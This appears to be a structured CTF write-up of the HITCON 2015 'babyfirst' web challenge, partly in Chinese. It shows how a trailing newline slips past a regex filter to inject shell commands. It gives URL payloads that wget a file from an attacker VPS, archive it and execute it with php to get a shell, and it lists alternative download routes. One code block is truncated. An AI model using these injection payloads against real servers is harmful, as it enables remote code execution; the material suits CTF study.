# hitcon-2015-babyfirst

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-804E8627D90297B1`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: RCE/hitcon-2015-babyfirst/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2015-babyfirst/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

该问题是正则表达式的一个特性，/^\w+$\ 中的 $ 当遇到字符串的结尾是换行符(%0a)时还是可以匹配。于是就解决了第一个问题，绕过了正则，同时利用换行符得以执行其他命令。 http://ip/?args[]=xxx%0a&args[]=touch&args[]=test

## Concept

该问题是正则表达式的一个特性，/^\w+$\ 中的 $ 当遇到字符串的结尾是换行符(%0a)时还是可以匹配。于是就解决了第一个问题，绕过了正则，同时利用换行符得以执行其他命令。 http://ip/?args[]=xxx%0a&args[]=touch&args[]=test

## Objective

Reproduce the documented solution for hitcon-2015-babyfirst and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- getshell
- getshell (command 2)
- 其他解法

## Tools

wget

## Phases

### exploitation: getshell

于是思路就出来了，先在自己的 vps 上创建一个 index.html: 接着执行

```php
');
```

### exploitation: getshell (command 2)

于是思路就出来了，先在自己的 vps 上创建一个 index.html: 接着执行

Documented artifact:
http://ip/?args[]=xxx%0a&args[]=mkdir&args[]=exploit   创建exploit文件夹

http://ip/?args[]=xxx%0a&args[]=cd&args[]=exploit%0a&args[]=wget&args[]=vps十进制地址   进入exploit文件夹，下载 vps 的 index.html文件。

http://ip/?args[]=xxx%0a&args[]=tar&args[]=cvf&args[]=archived&args[]=exploit 压缩文件夹

http://ip/?args[]=xxx%0a&args[]=php&args[]=archived  执行文件

### analysis: 其他解法

题目的核心就是将 PHP 源文件下载到服务器，因此还存在其他几种解法

```bash
1. busybox ftpget FTP 服务器

2. twistd telnet

3. wget VPS # VPS 302 重定向到 FTP 协议
```

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `RCE/hitcon-2015-babyfirst/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2015-babyfirst/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
